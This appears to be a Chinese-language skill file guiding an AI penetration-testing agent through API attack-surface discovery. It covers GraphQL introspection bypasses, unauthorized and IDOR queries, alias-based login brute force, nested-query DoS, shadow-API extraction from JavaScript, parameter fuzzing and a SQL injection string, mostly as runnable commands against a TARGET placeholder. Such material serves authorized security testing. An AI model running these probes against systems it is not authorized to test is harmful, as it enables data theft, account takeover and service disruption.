---
name: web-api-surface-deep
description: 目标是 API/SPA/GraphQL/gRPC 应用、需要挖出隐藏接口与参数面时调用。含 GraphQL 专测、影子 API 发现、schema 枚举、SPA 前端接口提取——解决"只知道首页不知道后端还有什么"的问题。
---

# API 攻击面深挖（GraphQL / 影子 API / Schema 枚举）

**适用**：目标有 GraphQL 端点、SPA 前端、移动端 API、或你怀疑存在未文档化的接口。

**与 `api-recon` 的分工**：`api-recon` 做**接口发现**（爬 bundle、抓流量）；本 skill 做**接口攻击面挖掘**（找到接口后，它还有什么参数、还有什么未授权变体、GraphQL 能查什么）。

---

## 一、GraphQL 专测（最容易出洞的 API 类型）

### 1.1 定位端点

```bash
for p in /graphql /api/graphql /v1/graphql /query /gql /graphiql /playground; do
  code=$(curl -s -o /dev/null -w "%{http_code}" -X POST "http://TARGET$p" \
    -H "Content-Type: application/json" -d '{"query":"{__typename}"}')
  [ "$code" != "404" ] && [ "$code" != "000" ] && echo "$p -> $code"
done
```

### 1.2 自动化审计（graphql-cop 已装）

```bash
graphql-cop -t http://TARGET/graphql
# 会检测：introspection、field duplication、batch query、别名滥用、
#        GET 方法、directive overloading、circular introspection 等
```

### 1.3 Introspection（拿 schema 是第一步）

```bash
# 标准 introspection
curl -s -X POST http://TARGET/graphql -H "Content-Type: application/json" \
  -d '{"query":"query{__schema{types{name kind fields{name args{name type{name kind ofType{name}}}}}}}"}' \
  | jq '.data.__schema.types[] | select(.kind=="OBJECT") | {name, fields: [.fields[].name]}'
```

**被禁用时的绕过**：
```
① 字段建议（错误消息泄露）
   {"query":"{ user { passwor } }"}   → "Did you mean password?"
   
② 用 __type 而不是 __schema
   {"query":"{__type(name:\"User\"){fields{name}}}}"}

③ 部分 introspection（只问 __schema.types.name）
   {"query":"query{__schema{types{name}}}}"}

④ GraphQL 建议引擎系统性枚举
   {"query":"{ a }"} 逐个字符试，靠 "Did you mean" 收敛

⑤ 用 clairvoyance 类工具做字典暴力
   （本机未装，可用字典法：从 JS bundle 里提取 query 名）
```

### 1.4 GraphQL 六大攻击面

```bash
# ① 未授权查询（去掉 token 重放所有 query）
curl -s -X POST http://TARGET/graphql -H "Content-Type: application/json" \
  -d '{"query":"{ users { id email role } }"}'
# 返回数据 = 未授权访问

# ② 嵌套攻击 / 资源耗尽（DoS）
{"query":"{ user { posts { author { posts { author { posts { title } } } } } } }"}

# ③ 别名滥用（单请求多次操作 → 绕速率限制）
{"query":"{ a:login(user:\"admin\",pass:\"1\"){ok} b:login(user:\"admin\",pass:\"2\"){ok} ... }"}

# ④ 批量查询（同一请求多个 mutation）
[{"query":"mutation{...}"},{"query":"mutation{...}"},...]

# ⑤ IDOR via node(id:)
{"query":"{ node(id:\"VXNlcjox\") { ... on User { id email phone } } }"}
# VXNlcjox = base64("User:1")，改数字枚举

# ⑥ 字段级授权缺失
{"query":"{ user(id:2) { id email role passwordHash apiToken internalNote } }"}
# 尝试在正常 query 里加敏感字段，看是否只靠前端隐藏
```

### 1.5 从 mutation 找提权

```bash
# 枚举所有 mutation
curl -s -X POST http://TARGET/graphql -H "Content-Type: application/json" \
  -d '{"query":"{__schema{mutationType{fields{name args{name type{name}}}}}}"}' | jq .

# 常见高危 mutation 名
updateUser, updateRole, setRole, addPermission, makeAdmin,
changePassword, resetPassword, updateEmail, transferOwnership
```

---

## 二、影子 API / 隐藏接口发现

### 2.1 从 JS 里挖（最有效）

```bash
# 用 katana 爬 + 提取
katana -u http://TARGET -jc -d 3 -silent | grep -oE '(/api/|/v[0-9]+/)[a-zA-Z0-9_/{}\-]+' | sort -u

# 直接扒 JS 里的字符串
for js in $(katana -u http://TARGET -silent | grep '\.js$' | head -20); do
  curl -s "$js" | grep -oE '["'"'"'](/api/|/v[0-9]+/)[a-zA-Z0-9_/-]+["'"'"']' | tr -d '"'"'"''
done | sort -u
```

### 2.2 版本与路径变体

```bash
# 同一接口的不同版本（老版本常少鉴权）
for v in v1 v2 v3 v0 beta internal legacy; do
  curl -s -o /dev/null -w "$v: %{http_code}\n" "http://TARGET/api/$v/users"
done

# 路径变体
/api/users  /api/user  /api/Users  /api/users/  /api/users.json
/api/users?format=json  /api/users?_method=GET
/api/users/1  /api/users/1.json  /api/users/1/edit
```

### 2.3 参数发现（arjun 已装）

```bash
arjun -u "http://TARGET/api/user" -m GET,POST --stable
# 输出隐藏参数（如 debug、admin、internal、format、callback）
```

### 2.4 从错误消息反推

```bash
# 故意触发错误，看是否泄露参数名/内部路径
curl -s "http://TARGET/api/user?id=" 
curl -s "http://TARGET/api/user" -X POST -H "Content-Type: application/json" -d '{}'
curl -s -X POST http://TARGET/graphql -d '{"query":"{"}'
# 关注：Missing required parameter: xxx / Unknown field: yyy
```

---

## 三、Schema 枚举（无 GraphQL 时的通用法）

```bash
# ① 参数类型探测（改类型看报错）
? id=1        → 正常
? id=abc      → cast error（泄露类型）
? id[]=1      → array（可能绕校验）
? id=1&id=2   → 取哪个

# ② 字段枚举（改字段名看过滤效果）
? sort=id / ? sort=created_at / ? sort=nonexistent
? fields=id,email,role,password
? include=comments,tags

# ③ 列表接口分页绕过（拿全量）
? limit=99999  /  ? limit=-1  /  ? page=0&size=0
? offset=0&count=-1

# ④ 过滤条件注入
? filter[role]=admin  /  ? where={"role":"admin"}
? q=' OR 1=1--
```

---

## 四、gRPC（有则试，服务器反射）

```bash
# 检查是否开启反射
grpcurl -plaintext TARGET:PORT list
grpcurl -plaintext TARGET:PORT describe

# 有反射则可以直接调
grpcurl -plaintext -d '{"id":1}' TARGET:PORT package.Service/Method
```

**本机未装 grpcurl**，如需使用先 `apt install grpcurl` 或下载二进制。若无反射则需 proto 文件。

---

## 五、移动端 API（如果有 APK/IPA）

```
1. 抓包拿接口（mitmproxy / ARTEX 的 traffic 库）
2. 看是否有硬编码的 api_key / secret（apk 里 strings 搜）
3. 常见问题：API 只靠 header 里的固定 key 认证 → key 泄露即全站可访问
4. 版本检查接口常泄露最新版本号与下载地址
```

---

## 六、判定与取证

```
vulnclass:
  graphql        → GraphQL 缺陷（introspection/未授权/嵌套DoS）
  shadow-api     → 影子接口未授权
  schema-enum    → Schema/参数枚举导致的越权
  api-misconfig  → API 配置错误

severity:
  critical → 未授权访问敏感数据、mutation 可改他人数据
  high     → introspection 泄露完整 schema + 未授权查询
  medium   → 仅能枚举参数/版本、字段级信息泄露
  low      → 仅发现隐藏端点但需认证
```

**证据要求**：
```
GraphQL 未授权：
  traffic_refs = [
    {role:"baseline", note:"带 token 的正常 query"},
    {role:"proof",    note:"不带 token 的同一 query 仍返回数据"}
  ]

影子 API：
  {role:"proof", note:"从 JS 提取的路径 + 直接访问返回 200 与业务数据"}
```

排除时：
```
record_fact(
  summary="<API> 未发现未授权/影子接口",
  detail="GraphQL introspection 已禁用且字段建议已关；试了 /api/v1 /api/v2 /beta /internal 共 12 个路径变体均 404/401；arjun 扫 3 类字典无新参数；JS bundle 提取 47 个路径全部需认证",
  confidence="inferred"
)
```

---

## 七、完成定义

- [ ] 已定位 GraphQL 端点（7 个常见路径都试）
- [ ] 已跑 graphql-cop 全量检测
- [ ] Introspection 成功或已试 5 种绕过
- [ ] GraphQL 六大攻击面（未授权/嵌套/别名/批量/node(id)/字段级）都试过
- [ ] 已从 JS bundle 提取路径（katana + grep）
- [ ] 版本变体（v1/v2/beta/internal）与路径变体已试
- [ ] arjun 扫过隐藏参数
- [ ] 确认 → finding 带 baseline+proof
- [ ] 排除 → fact 列明试过的路径与检测项
